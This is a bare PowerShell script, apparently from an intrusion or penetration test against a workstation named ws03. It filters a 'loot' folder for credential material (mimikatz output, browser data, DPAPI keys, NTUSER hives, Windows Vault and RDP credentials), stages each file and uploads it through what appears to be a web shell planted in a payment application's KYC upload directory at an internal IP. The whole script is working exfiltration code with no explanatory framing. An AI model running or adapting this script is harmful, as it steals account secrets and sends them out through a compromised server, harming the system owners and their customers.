$ErrorActionPreference='Continue'
$W='ws03'; $L="C:\Temp\loot\$W"; $P='C:\Temp\push'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
"PUSH_DIR"
Get-ChildItem $L -Recurse -File | ? { $_.FullName -match '\\mimi\\|Edge User Data|Protect_|NTUSER|\\Credentials|\\Vault|Terminal Server Client' } | % {
  $rel=$_.FullName.Substring($L.Length+1) -replace '\\','__' -replace ' ','_'
  $t="$P\i230_$W__$rel"
  for($i=0;$i -lt 5;$i++){ Copy-Item -Force -LiteralPath $_.FullName -Destination $t -EA 0; if((Get-Item $t -EA 0).Length -gt 0){break}; Start-Sleep 2 }
  if(Test-Path $t){ try{ $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+(Split-Path $t -Leaf), $t) | Out-Null; "UP $((Get-Item $t).Length) $((Split-Path $t -Leaf))" } catch { "UPERR $($_.Exception.Message) $rel" } } else { "COPYFAIL $rel" }
}
"=== PROTREE"
Get-ChildItem 'C:\Temp\loot' -Recurse -File | ? { $_.FullName -match 'Protect_|Terminal Server Client' } | % { "$($_.Length)|$($_.FullName)" }
"=== END"
